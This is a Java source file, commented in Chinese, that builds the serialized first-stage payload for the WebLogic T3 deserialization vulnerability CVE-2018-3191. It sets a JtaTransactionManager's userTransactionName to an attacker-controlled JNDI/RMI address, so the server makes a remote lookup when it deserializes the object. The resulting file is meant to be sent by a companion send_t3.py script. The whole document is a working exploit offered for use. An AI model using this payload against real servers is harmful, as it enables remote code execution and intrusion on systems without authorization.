import com.bea.core.repackaged.springframework.transaction.jta.JtaTransactionManager;

import java.io.FileOutputStream;
import java.io.ObjectOutputStream;

public class T3Cve20183191PayloadBuilder {
    public static void main(String[] args) throws Exception {
        // 输出文件，后面交给 send_t3.py 作为 T3 消息体发送。
        String output = args.length > 0 ? args[0] : "payload.ser";

        // 攻击端 JNDI 地址。这个地址必须能被 WebLogic 服务端访问到。
        String jndiUrl = args.length > 1 ? args[1] : "rmi://127.0.0.1:1099/exp";

        // 1. JtaTransactionManager 是 WebLogic classpath 中自带的事务管理类。
        JtaTransactionManager manager = new JtaTransactionManager();

        // 2. userTransactionName 会在反序列化恢复对象时被拿去做 JNDI lookup。
        manager.setUserTransactionName(jndiUrl);

        // 3. 关闭本地自动探测，只保留 userTransactionName 触发的外部 JNDI 查找。
        manager.setAutodetectUserTransaction(false);
        manager.setAutodetectTransactionManager(false);

        // 4. 序列化这个对象，生成第一阶段 payload。
        try (ObjectOutputStream objectStream = new ObjectOutputStream(new FileOutputStream(output))) {
            objectStream.writeObject(manager);
        }
    }
}